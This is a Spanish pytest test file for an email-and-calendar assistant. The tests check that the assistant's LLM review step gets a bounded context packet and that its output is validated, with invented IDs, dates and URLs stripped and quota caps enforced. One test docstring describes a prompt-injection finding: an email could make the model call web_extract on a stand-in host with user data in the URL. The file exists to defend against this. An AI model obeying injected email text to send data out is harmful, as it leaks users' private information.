"""El repaso cruzado (tipo Dot): paquete acotado, contrato de salida y conversión a eventos.

Los dos casos reales de la persona viven en `tests/fixtures/repaso-dot.json`:
BitsxLaMarató contra Aina Hack (mismo fin de semana, 24 h para confirmar) y
DiR Campus (consulta del 21 nov sin respuesta + subida de cuota).
"""

from __future__ import annotations

import json
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

from lasecre import eventos, productores, repaso

FIXTURE = Path(__file__).resolve().parent / "fixtures" / "repaso-dot.json"
CASOS = {c["nombre"]: c for c in json.loads(FIXTURE.read_text(encoding="utf-8"))["casos"]}


def montar(nombre: str, tmp_path: Path):
    caso = CASOS[nombre]
    escenario = repaso.escenario_de_fixture(caso, tmp_path)
    paquete = repaso.construir_paquete(**escenario.para_paquete())
    return caso, escenario, paquete


def respuesta(caso: dict, paquete: repaso.Paquete) -> str:
    texto = json.dumps(caso["respuesta_modelo"], ensure_ascii=False)
    for clave, id_ in paquete.ids_por_clave.items():
        texto = texto.replace("{{" + clave + "}}", id_)
    return texto


# --- caso 1: BitsxLaMarató contra Aina Hack -------------------------------------------


def test_bits_dispara_el_repaso_y_sale_en_alta(tmp_path):
    caso, escenario, _ = montar("bits-vs-aina-hack", tmp_path)
    bits = escenario.libro.por_clave("gmail:bits-1")
    assert bits.urgencia == caso["esperado"]["urgencia_disparo"] == "alta"
    evento = eventos.como_evento(bits)
    assert productores.requiere_repaso_inmediato(evento, escenario.ahora)


def test_el_paquete_junta_bits_y_aina_con_fechas_ids_y_contexto(tmp_path):
    _, _, paquete = montar("bits-vs-aina-hack", tmp_path)
    texto = paquete.texto
    bits, aina = paquete.ids_por_clave["gmail:bits-1"], paquete.ids_por_clave["gmail:aina-1"]
    assert bits in texto and aina in texto
    assert "bitsxlamarató (11-13 dic)" in texto and "porks in paris" in texto
    # El plazo de Bits, con su hora (Madrid) y de dónde sale.
    linea_bits = next(l for l in texto.splitlines() if l.startswith(f"- {bits}"))
    assert "vence 2026-12-05 17:15" in linea_bits and "24 h" in linea_bits
    assert "hilo bits-1" in linea_bits and "marta@uni.example" in linea_bits
    # El disparo va primero y el calendario está dentro.
    assert texto.index(bits) < texto.index(aina)
    assert "Aina Hack (Porks in Paris)" in texto and "2026-12-11" in texto
    assert paquete.tokens <= repaso.PRESUPUESTO_TOKENS


def test_bits_vs_aina_se_convierte_en_un_evento_con_enlaces_exactos(tmp_path):
    caso, escenario, paquete = montar("bits-vs-aina-hack", tmp_path)
    hechos, rechazos = repaso.eventos_de_respuesta(respuesta(caso, paquete), paquete)
    assert rechazos == []
    [e] = hechos
    ids = sorted([paquete.ids_por_clave[c] for c in caso["esperado"]["evidencias"]])
    assert e.clave == f"repaso:solape:{'+'.join(ids)}"
    assert (e.origen, e.grupo, e.urgencia) == ("repaso", "agenda", "alta")
    assert e.url_externa == caso["esperado"]["url_externa"]
    assert e.contexto["repaso"]["evidencia_ids"] == ids
    assert e.contexto["enlaces"][paquete.ids_por_clave["gmail:aina-1"]] == \
        "https://mail.google.com/mail/u/marta@example.com/#inbox/aina-1"
    assert e.contexto["gmail_hilo"] == "bits-1"
    assert "decide cuál haces" in e.detalle_md and e.sensible is True


# --- caso 2: DiR Campus -----------------------------------------------------------------


def test_dir_campus_junta_el_enviado_sin_respuesta_y_la_subida(tmp_path):
    caso, escenario, paquete = montar("dir-campus-sin-respuesta", tmp_path)
    lazo, subida = (paquete.ids_por_clave["lazo:google:dir-1:m-dir"],
                    paquete.ids_por_clave["gmail:dir-2"])
    assert lazo in paquete.texto and subida in paquete.texto
    linea_lazo = next(l for l in paquete.texto.splitlines() if l.startswith(f"- {lazo}"))
    assert "enviado 2026-11-21" in linea_lazo and "DiR Campus" in linea_lazo
    hechos, rechazos = repaso.eventos_de_respuesta(respuesta(caso, paquete), paquete)
    assert rechazos == []
    [e] = hechos
    assert e.url_externa == caso["esperado"]["url_externa"]
    assert e.urgencia == "normal"


def test_la_subida_de_dir_dispara_el_repaso_por_dinero(tmp_path):
    _, escenario, _ = montar("dir-campus-sin-respuesta", tmp_path)
    evento = eventos.como_evento(escenario.libro.por_clave("gmail:dir-2"))
    assert "dinero" in productores.motivos_repaso(evento, escenario.ahora)


# --- contrato de salida -----------------------------------------------------------------


@pytest.fixture
def bits(tmp_path):
    caso, _, paquete = montar("bits-vs-aina-hack", tmp_path)
    return caso, paquete


def _una(paquete, **cambios):
    base = {"tipo": "solape", "titulo": "choque", "por_que": "x", "accion": "y",
            "evidencia_ids": [paquete.ids_por_clave["gmail:bits-1"],
                              paquete.ids_por_clave["gmail:aina-1"]],
            "urgencia": "alta", "cuando": None}
    return json.dumps({"hallazgos": [{**base, **cambios}]})


def test_una_evidencia_inventada_tira_el_hallazgo(bits):
    _, paquete = bits
    hechos, rechazos = repaso.eventos_de_respuesta(
        _una(paquete, evidencia_ids=["ev_zzzzzzzz", paquete.ids_por_clave["gmail:bits-1"]]), paquete)
    assert hechos == [] and "ev_zzzzzzzz" in rechazos[0]


def test_una_fecha_que_no_esta_en_la_evidencia_se_quita_y_el_hallazgo_sigue(bits):
    """Con el estado real, gpt-6.2-sol leyó el correo de Aina Hack
    (`correo_leer`), vio la acreditación del viernes 11 a las 16:00 y la puso
    en `cuando`: el validador tiraba el solape Bits/Aina entero. La fecha que
    no sale del paquete no se publica como «Cuándo», pero el hallazgo vale."""
    _, paquete = bits
    hechos, rechazos = repaso.eventos_de_respuesta(_una(paquete, cuando="2026-12-11T16:00"), paquete)
    [evento] = hechos
    assert "Cuándo" not in evento.detalle_md and "16:00" not in evento.detalle_md
    assert len(rechazos) == 1 and "cuando" in rechazos[0] and "se quita" in rechazos[0]


def test_un_cuando_que_no_es_texto_tambien_se_quita(bits):
    _, paquete = bits
    [evento], rechazos = repaso.eventos_de_respuesta(_una(paquete, cuando=20261211), paquete)
    assert "Cuándo" not in evento.detalle_md and rechazos


def test_una_fecha_de_la_evidencia_vale_aunque_sea_de_dia_completo(bits):
    _, paquete = bits
    cal = paquete.ids_por_clave["cal:cal-aina"]
    hechos, _ = repaso.eventos_de_respuesta(
        _una(paquete, cuando="2026-12-11",
             evidencia_ids=[paquete.ids_por_clave["gmail:bits-1"], cal]), paquete)
    assert len(hechos) == 1


def test_las_urls_del_modelo_se_quitan(bits):
    _, paquete = bits
    [e], _ = repaso.eventos_de_respuesta(
        _una(paquete, accion="mira https://inventada.example/x y decide"), paquete)
    assert "inventada" not in e.detalle_md and "inventada" not in json.dumps(e.contexto)


def test_como_mucho_dos_hallazgos(bits):
    _, paquete = bits
    uno = json.loads(_una(paquete))["hallazgos"][0]
    hechos, rechazos = repaso.eventos_de_respuesta(
        json.dumps({"hallazgos": [uno, {**uno, "titulo": "b"}, {**uno, "titulo": "c"}]}), paquete)
    assert len(hechos) <= repaso.MAX_HALLAZGOS == 2
    assert any("sobra" in r for r in rechazos)


def test_un_solape_necesita_dos_evidencias(bits):
    _, paquete = bits
    hechos, rechazos = repaso.eventos_de_respuesta(
        _una(paquete, evidencia_ids=[paquete.ids_por_clave["gmail:bits-1"]]), paquete)
    assert hechos == [] and rechazos


def test_sin_respuesta_necesita_un_lazo(bits):
    _, paquete = bits
    hechos, _ = repaso.eventos_de_respuesta(_una(paquete, tipo="sin_respuesta"), paquete)
    assert hechos == []


def test_un_plazo_necesita_una_fecha_de_menos_de_48_h(bits):
    _, paquete = bits
    hechos, _ = repaso.eventos_de_respuesta(
        _una(paquete, tipo="plazo", evidencia_ids=[paquete.ids_por_clave["gmail:bits-1"]]), paquete)
    assert len(hechos) == 1
    hechos, _ = repaso.eventos_de_respuesta(
        _una(paquete, tipo="plazo", evidencia_ids=[paquete.ids_por_clave["cal:cal-aina"]]), paquete)
    assert hechos == []


@pytest.mark.parametrize("texto", ["", "nada que decir", "{\"hallazgos\": []}", "```json\n{\"hallazgos\": []}\n```"])
def test_sin_hallazgos_o_ilegible_no_da_eventos(bits, texto):
    _, paquete = bits
    hechos, _ = repaso.eventos_de_respuesta(texto, paquete)
    assert hechos == []


def test_el_json_puede_venir_en_un_bloque_de_codigo(bits):
    _, paquete = bits
    hechos, _ = repaso.eventos_de_respuesta(f"```json\n{_una(paquete)}\n```", paquete)
    assert len(hechos) == 1


def test_lo_ya_avisado_no_se_repite(bits, tmp_path):
    _, paquete = bits
    [e], _ = repaso.eventos_de_respuesta(_una(paquete), paquete)
    libro = eventos.Libro(tmp_path / "otro")
    assert repaso.nuevos([e], libro.por_clave) == [e]
    libro.registrar(e, datetime(2026, 12, 4, 17, tzinfo=timezone.utc))
    assert repaso.nuevos([e], libro.por_clave) == []


# --- presupuesto y determinismo -----------------------------------------------------------


def test_el_paquete_respeta_el_presupuesto_y_dice_lo_que_deja_fuera(bits, tmp_path):
    caso, _ = bits
    escenario = repaso.escenario_de_fixture(caso, tmp_path / "grande")
    datos = escenario.para_paquete()
    datos["calendario"] = [{"id": f"c{i}", "titulo": f"evento largo de relleno número {i} " * 3,
                            "inicio": f"2026-12-{5 + i % 9:02d}T10:00:00+01:00",
                            "fin": f"2026-12-{5 + i % 9:02d}T11:00:00+01:00"} for i in range(300)]
    datos["frentes_md"] = "- frente de relleno\n" * 2000
    paquete = repaso.construir_paquete(**datos, presupuesto=3000)
    assert paquete.tokens <= 3000
    assert "omitidos" in paquete.texto
    # Lo disparado no se recorta nunca.
    assert paquete.ids_por_clave["gmail:bits-1"] in paquete.texto


def test_el_paquete_es_determinista(bits, tmp_path):
    caso, paquete = bits
    otra = repaso.construir_paquete(**repaso.escenario_de_fixture(caso, tmp_path / "b").para_paquete())
    # Los short_id del libro son aleatorios: se comparan con las claves.
    def normal(p):
        texto = p.texto
        for clave, id_ in p.ids_por_clave.items():
            texto = texto.replace(id_, clave)
        return texto
    assert normal(otra) == normal(paquete)


def test_el_prompt_lleva_el_contrato_y_las_herramientas_de_lectura(bits):
    _, paquete = bits
    texto = repaso.prompt(paquete)
    assert paquete.texto in texto
    for cosa in ("evidencia_ids", "in:sent", "correo_buscar", "0, 1 o 2",
                 "No inventes fechas", "JSON", "No tienes web"):
        assert cosa in texto, cosa
    assert "web_search" not in texto and "web_extract" not in texto
    assert set(repaso.HERRAMIENTAS_LECTURA) >= {"correo_buscar", "correo_leer", "todoist_tareas",
                                                "memoria_leer", "eventos_recientes"}
    assert not {"correo_enviar", "calendario_crear", "todoist_crear", "memoria_guardar"} \
        & set(repaso.HERRAMIENTAS_LECTURA)


def test_el_repaso_no_tiene_web_para_que_una_inyeccion_no_saque_datos_por_url():
    """Hallazgo #12 de Fable: con `correo_leer` y la web abierta, un correo con
    una inyección podía pedir `web_extract("https://x.example/?d=<datos>")`."""
    assert not {"web_search", "web_extract"} & set(repaso.HERRAMIENTAS_LECTURA)
    assert not any(h.startswith(("web", "browser")) for h in repaso.HERRAMIENTAS_LECTURA)


def test_lineas_para_el_buenos_dias_ordenan_por_vencimiento(tmp_path):
    caso, escenario, _ = montar("bits-vs-aina-hack", tmp_path)
    ahora = datetime(2026, 12, 5, 7, 0, tzinfo=timezone.utc)
    filas = escenario.libro.recientes(limite=20)
    lineas = repaso.lineas_avisos_abiertos(filas, ahora)
    assert "vence hoy 17:15" in lineas[0] and "bitsxlamarató" in lineas[0]
    assert any("aina hack" in l for l in lineas)
    assert all("ev_" in l for l in lineas)
    # Lo resuelto o de CI no sale.
    libro = escenario.libro
    libro.registrar(eventos.Evento.desde_dict({"clave": "ci:x", "origen": "ci", "grupo": "ci",
                                               "titulo": "CI en rojo"}), ahora)
    assert not any("CI en rojo" in l for l in repaso.lineas_avisos_abiertos(
        libro.recientes(limite=20), ahora + timedelta(minutes=1)))


def test_lo_que_no_gasta_una_seccion_pasa_a_las_demas(bits, tmp_path):
    """Con datos reales se omitían 21 avisos con medio presupuesto sin usar."""
    caso, _ = bits
    datos = repaso.escenario_de_fixture(caso, tmp_path / "mucho").para_paquete()
    libro = eventos.Libro(tmp_path / "mucho")
    for i in range(40):
        libro.registrar(eventos.Evento.desde_dict({
            "clave": f"gmail:x{i}", "origen": "correo", "grupo": "correo",
            "titulo": f"aviso distinto número {i} sobre el asunto {i * 7919} de la semana"}),
            datos["ahora"] - timedelta(hours=i))
    datos["eventos"] = libro.recientes(limite=200)
    datos["calendario"], datos["frentes_md"] = [], ""
    paquete = repaso.construir_paquete(**datos)
    assert paquete.omitidos == {} and paquete.tokens <= repaso.PRESUPUESTO_TOKENS


def _registrar(libro, clave, titulo, cuando, origen="correo-importante", grupo="correo",
               urgencia="normal"):
    libro.registrar(eventos.Evento.desde_dict({"clave": clave, "origen": origen, "grupo": grupo,
                                               "urgencia": urgencia, "titulo": titulo}), cuando)


def test_los_avisos_de_muestra_y_prueba_no_entran_ni_en_el_paquete_ni_en_el_buenos_dias(tmp_path):
    """En el libro real de la persona seguían abiertos los avisos de
    `secre-bark-muestra.py` («Ana Ejemplo», «Asignatura de ejemplo», el ticket
    de demo) y la prueba de la página del aviso, dos de ellos en alta."""
    caso, escenario, _ = montar("bits-vs-aina-hack", tmp_path)
    antes = escenario.ahora - timedelta(days=9)
    _registrar(escenario.libro, "muestra:correo:hilo-demo", "Ana Ejemplo te pide la memoria hoy",
               antes, urgencia="alta")
    _registrar(escenario.libro, "muestra:agenda:entrega", "Entrega de la práctica 2 mañana",
               antes, origen="muestra", grupo="agenda", urgencia="alta")
    _registrar(escenario.libro, "prueba:pagina-aviso", "Prueba: toca para abrir la página",
               antes, origen="prueba", urgencia="baja")
    paquete = repaso.construir_paquete(**escenario.para_paquete())
    for cosa in ("Ana Ejemplo", "práctica 2", "Prueba:"):
        assert cosa not in paquete.texto
    assert not any(e.clave.startswith(("muestra:", "prueba:")) for e in paquete.evidencias.values())
    lineas = repaso.lineas_avisos_abiertos(escenario.libro.recientes(limite=20),
                                           escenario.ahora, dias=30)
    assert lineas and not any("Ana Ejemplo" in l or "práctica 2" in l for l in lineas)


def test_un_aviso_alto_de_hace_una_semana_no_pasa_delante_de_lo_reciente(tmp_path):
    """La llamada cancelada de Muply (alta, 26 nov) salía la primera del
    paquete del 5 dic, por delante de todo lo de esta semana."""
    ahora = datetime(2026, 12, 5, 16, 0, tzinfo=timezone.utc)
    libro = eventos.Libro(tmp_path)
    _registrar(libro, "gmail:muply", "se ha cancelado la llamada de muply del 27 nov",
               ahora - timedelta(days=9), urgencia="alta")
    _registrar(libro, "gmail:ineco", "puedes pedir una beca ineco-upc", ahora - timedelta(days=1))
    paquete = repaso.construir_paquete(ahora, eventos=libro.recientes(limite=20))
    assert paquete.texto.index("beca ineco") < paquete.texto.index("muply")


def test_la_telemetria_de_la_caja_no_entra_en_el_paquete(tmp_path):
    """`secre-aviso` deja la telemetría rutinaria en el libro como `baja` y
    `contexto["telemetria"]` (W3): no pide nada a la persona y no se repasa."""
    ahora = datetime(2026, 12, 5, 10, tzinfo=timezone.utc)
    libro = eventos.Libro(tmp_path)
    libro.registrar(eventos.como_telemetria(eventos.Evento.desde_dict({
        "clave": "caja:limpieza", "origen": "secre-aviso", "grupo": "correo",
        "titulo": "limpieza semanal hecha: 12 gb liberados"})), ahora - timedelta(hours=2))
    _registrar(libro, "gmail:tfg", "tu tutor del tfg propone reunión el martes", ahora - timedelta(hours=1))
    paquete = repaso.construir_paquete(ahora, eventos=libro.recientes(limite=20))
    assert "limpieza semanal" not in paquete.texto and "tutor del tfg" in paquete.texto
    assert "caja:limpieza" not in paquete.ids_por_clave
    assert repaso.de_telemetria(libro.por_clave("caja:limpieza"))


# --- huella del paquete -------------------------------------------------------------------


def test_la_huella_no_cambia_con_el_reloj_ni_con_el_disparo(bits, tmp_path):
    caso, paquete = bits
    datos = repaso.escenario_de_fixture(caso, tmp_path / "h").para_paquete()
    uno = repaso.construir_paquete(**datos)
    luego = repaso.construir_paquete(**{**datos, "ahora": datos["ahora"] + timedelta(minutes=40),
                                        "disparo": ""})
    assert uno.texto != luego.texto   # la cabecera lleva la hora y el disparo
    assert repaso.huella_paquete(uno) == repaso.huella_paquete(luego)
    assert len(repaso.huella_paquete(uno)) == 64
    # Otro libro con los mismos avisos (otros short_id) da la misma huella.
    assert repaso.huella_paquete(paquete) == repaso.huella_paquete(uno)


def test_la_huella_cambia_si_cambia_la_evidencia(bits, tmp_path):
    caso, _ = bits
    escenario = repaso.escenario_de_fixture(caso, tmp_path / "c")
    base = repaso.huella_paquete(repaso.construir_paquete(**escenario.para_paquete()))
    datos = escenario.para_paquete()
    otra_cita = repaso.construir_paquete(**{**datos, "calendario": datos["calendario"] + [
        {"id": "cal-nuevo", "titulo": "cena", "inicio": "2026-12-06T21:00:00+01:00"}]})
    otro_frente = repaso.construir_paquete(**{**datos, "frentes_md": "- algo nuevo"})
    caida = repaso.construir_paquete(**datos, notas=["calendario (RuntimeError)"])
    _registrar(escenario.libro, "gmail:aina-1", "aina hack cambia de sede", escenario.ahora)
    repetido = repaso.construir_paquete(**escenario.para_paquete())
    huellas = {base} | {repaso.huella_paquete(p) for p in (otra_cita, otro_frente, caida, repetido)}
    assert len(huellas) == 5


# --- frenos de gasto ----------------------------------------------------------------------


def _foto(usado_5h: float, usado_semana: float = 10.0, *, estado: str = "ok", agotada=False):
    cuotas = pytest.importorskip("lasecre.cuotas")
    from lasecre.limites import Ventana

    ahora = datetime(2026, 12, 5, 10, tzinfo=timezone.utc)
    reinicio = ahora + timedelta(hours=3)
    cuenta = cuotas.CuentaFoto("cuenta-a", 40, (Ventana("5 h", usado_5h, reinicio),
                                                 Ventana("semana", usado_semana, reinicio + timedelta(days=3))),
                               ahora)
    if agotada:
        cuenta = cuotas.CuentaFoto("cuenta-a", 40, (Ventana("5 h", 99.0, reinicio),), ahora)
    return cuotas.Foto(ahora, (cuotas.Suscripcion("codex", "codexMulti", (cuenta,), estado, "proxy", 20.0),))


AHORA_FRENO = datetime(2026, 12, 5, 10, 30, tzinfo=timezone.utc)


@pytest.mark.parametrize("foto,frena", [
    (None, False),                                  # sin foto: decide el tope diario
    (_foto(50), False),
    (_foto(79.5), False),                           # 20,5 % libre
    (_foto(81), True),                              # 19 % libre en la de 5 h
    (_foto(10, 85), True),                          # 15 % libre en la semanal
    (_foto(0, agotada=True), True),
    (_foto(95, estado="caida"), False),             # caída: no se sabe, no frena
    (_foto(95, estado="sin_dato"), False),
])
def test_la_cuota_de_codex_frena_por_debajo_de_la_reserva(foto, frena):
    motivo = repaso.motivo_cuota(foto, AHORA_FRENO, 20.0)
    assert bool(motivo) is frena, motivo


def test_la_reserva_se_configura_y_una_ventana_reiniciada_no_cuenta():
    assert repaso.motivo_cuota(_foto(70), AHORA_FRENO, 35.0)
    assert not repaso.motivo_cuota(_foto(70), AHORA_FRENO, 20.0)
    assert not repaso.motivo_cuota(_foto(90), AHORA_FRENO + timedelta(hours=4), 20.0)
    assert repaso.reserva_pct({"SECRE_REPASO_RESERVA_PCT": "15"}) == 15.0
    assert repaso.reserva_pct({}) == repaso.RESERVA_PCT == 20.0
    assert repaso.reserva_pct({"SECRE_REPASO_RESERVA_PCT": "mucho"}) == 20.0
    assert repaso.tope_dia({"SECRE_REPASO_TOPE_DIA": "40_000"}) == 40_000
    assert repaso.tope_dia({}) == repaso.TOPE_DIA == 80_000


def test_el_tope_diario_suma_los_tokens_nuevos_de_hoy_en_madrid():
    ahora = datetime(2026, 12, 5, 22, 30, tzinfo=timezone.utc)   # 23:30 en Madrid
    filas = [
        {"cuando": "2026-12-04T22:59:00+00:00", "uso": {"nuevos": 50_000}},   # 23:59 del 4 en Madrid
        {"cuando": "2026-12-04T23:01:00+00:00", "uso": {"nuevos": 30_000, "cache": 90_000}},
        {"cuando": "2026-12-05T12:00:00+00:00", "uso": {"nuevos": 45_000}},
        {"cuando": "2026-12-05T13:00:00+00:00", "saltado": "cuota", "uso": {"nuevos": 0}},
        {"cuando": "2026-12-05T14:00:00+00:00"},                               # sin uso
        "basura",
    ]
    assert repaso.tokens_del_dia(filas, ahora) == 75_000
    assert not repaso.tope_alcanzado(filas, ahora, 80_000)
    assert "75000" in repaso.tope_alcanzado(filas, ahora, 75_000)


# --- métricas de resultado ----------------------------------------------------------------


def test_metricas_del_repaso_sin_modelo():
    ahora = datetime(2026, 12, 7, 12, tzinfo=timezone.utc)
    t = lambda **k: (ahora - timedelta(**k)).isoformat()   # noqa: E731
    filas = [
        {"cuando": t(days=4), "hallazgos": [{"clave": "repaso:a"}], "emitidos": {"repaso:a": "enviado"},
         "uso": {"nuevos": 20_000, "cache": 50_000}},
        {"cuando": t(days=3, hours=1), "hallazgos": [{"clave": "repaso:b"}],
         "emitidos": {"repaso:b": "enviado"}, "uso": {"nuevos": 10_000, "cache": 30_000}},
        {"cuando": t(days=3), "hallazgos": [], "emitidos": {}, "uso": {"nuevos": 8_000}},
        {"cuando": t(days=9), "hallazgos": [{"clave": "repaso:viejo"}],
         "emitidos": {"repaso:viejo": "enviado"}, "uso": {"nuevos": 99_000}},
        {"cuando": t(hours=2), "hallazgos": [{"clave": "repaso:c"}], "emitidos": {"repaso:c": "enviado"},
         "uso": {"nuevos": 5_000, "cache": 1_000}},
        {"cuando": t(hours=1), "saltado": "sin_cambios", "uso": {"nuevos": 0}},
        {"cuando": t(hours=1), "saltado": "cuota", "uso": {"nuevos": 0}},
        {"cuando": t(minutes=30), "saltado": "tope_diario", "uso": {"nuevos": 0}},
        {"cuando": t(minutes=5), "seco": True, "hallazgos": [{"clave": "x"}]},   # no cuenta
    ]
    libro = [
        # a: resuelto por la persona a las 30 h.
        {"clave": "repaso:a", "estado": "resuelto",
         "contexto": {"cierre": "respondido", "cerrado_en": t(days=4, hours=-30)}},
        # b: la persona contestó desde la app a las 60 h; sigue abierto.
        {"clave": "repaso:b", "estado": "abierto", "contexto": {},
         "respuestas": [{"cuando": t(days=3, hours=-59)}]},
        # viejo: caducó, no lo tocó nadie.
        {"clave": "repaso:viejo", "estado": "resuelto",
         "contexto": {"cierre": "caducado", "cerrado_en": t(days=6)}},
    ]
    m = repaso.metricas_repaso(filas, libro, ahora)
    assert m["pasadas"] == 8 and m["ejecutadas"] == 5 and m["emitidos"] == 4 and m["hallazgos"] == 4
    assert m["saltados"] == {"cuota": 1, "tope_diario": 1, "sin_cambios": 1}
    assert m["tokens"]["hoy"] == {"nuevos": 5_000, "cache": 1_000}
    assert m["tokens"]["7d"] == {"nuevos": 43_000, "cache": 81_000}
    # c (hace 2 h) aún no se juzga.
    assert m["acciones"]["48h"] == {"evaluables": 3, "resueltos": 1, "tocados": 1}
    assert m["acciones"]["72h"] == {"evaluables": 3, "resueltos": 1, "tocados": 2}
    assert m["tasa_accion"] == round(2 / 3, 3)
    assert m["fraccion_sin_hallazgos"] == 0.2


def test_metricas_vacias_y_con_filas_del_libro_de_verdad(tmp_path):
    vacio = repaso.metricas_repaso([], [], datetime(2026, 12, 7, tzinfo=timezone.utc))
    assert vacio["pasadas"] == 0 and vacio["tasa_accion"] is None
    assert vacio["fraccion_sin_hallazgos"] is None
    libro = eventos.Libro(tmp_path)
    t0 = datetime(2026, 12, 1, 9, tzinfo=timezone.utc)
    _registrar(libro, "repaso:solape:ev_a+ev_b", "choca bits con aina", t0, origen="repaso", grupo="agenda")
    libro.aplicar_cierres([(libro.por_clave("repaso:solape:ev_a+ev_b"), "respondido")],
                          t0 + timedelta(hours=10))
    m = repaso.metricas_repaso([{"cuando": t0.isoformat(), "hallazgos": [{}],
                                 "emitidos": {"repaso:solape:ev_a+ev_b": "enviado"}}],
                               libro.recientes(limite=10, activos=False), t0 + timedelta(days=5))
    assert m["acciones"]["48h"]["resueltos"] == 1 and m["tasa_accion"] == 1.0


def test_el_detalle_no_lleva_ids_ni_etiquetas_en_negrita(bits):
    """Revisión de lenguaje, fase D: el detalle volcaba «**De dónde sale:**»
    y líneas del paquete con `ev_…` y «[correo·normal]»."""
    from lasecre.linter_estilo import revisar

    _, paquete = bits
    cal = paquete.ids_por_clave["cal:cal-aina"]
    [e], _ = repaso.eventos_de_respuesta(
        _una(paquete, cuando="2026-12-11",
             evidencia_ids=[paquete.ids_por_clave["gmail:bits-1"], cal]), paquete)
    assert "**" not in e.detalle_md and "ev_" not in e.detalle_md and "·" not in e.detalle_md
    assert "Es el viernes 11 de diciembre." in e.detalle_md and "Lo he visto en:" in e.detalle_md
    # Las evidencias se citan como llegaron: el aviso de Bits (2026-12-01) trae
    # «(11-13 dic)», de antes de la regla de meses enteros (2026-12-08).
    propio, _ = e.detalle_md.split("Lo he visto en:")
    assert [f.regla for f in revisar([propio], aviso=True)] == []
    assert [f.regla for f in revisar([e.detalle_md], aviso=True)] in ([], ["mes_abreviado"])


def test_la_fecha_para_dueno_lleva_el_dia_y_el_mes_enteros():
    assert repaso.fecha_para_dueno("2026-12-11") == "el viernes 11 de diciembre"
    assert repaso.fecha_para_dueno("2026-12-11T16:00") == "el viernes 11 de diciembre a las 16:00"
    assert repaso.fecha_para_dueno("no es fecha") == ""


def test_evidencia_de_fila_admite_plazo_con_fuente_cadena(tmp_path):
    """Regresión real (2026-12-08): `vigilante_raco` guarda `plazo.fuente`
    como URL (`str`) y sin `texto`; `evidencia_de_fila` no debe lanzar
    `AttributeError: 'str' object has no attribute 'get'`."""
    libro = eventos.Libro(tmp_path)
    t0 = datetime(2026, 12, 8, 17, 0, tzinfo=timezone.utc)
    libro.registrar(eventos.Evento(
        clave="raco:CAP-GIA:lab-12",
        origen="raco",
        grupo="agenda",
        urgencia="normal",
        titulo="CAP-GIA · Lab 12",
        resumen="Plazo: 14 dic 10:59. Fuente: Racó.",
        contexto={
            "plazo": {
                "vence": "2026-12-14T10:59:00+01:00",
                "fuente": "https://api.fib.upc.edu/v2/jo/practiques",
                "plazo_confirmado": True,
            },
        },
    ), t0)
    fila = libro.por_clave("raco:CAP-GIA:lab-12")
    ev = repaso.evidencia_de_fila(fila)
    assert "confirmado" in ev.linea
    assert "https://api.fib.upc.edu/v2/jo/practiques" in ev.linea
    assert "«»" not in ev.linea
    assert len(ev.fechas) == 2
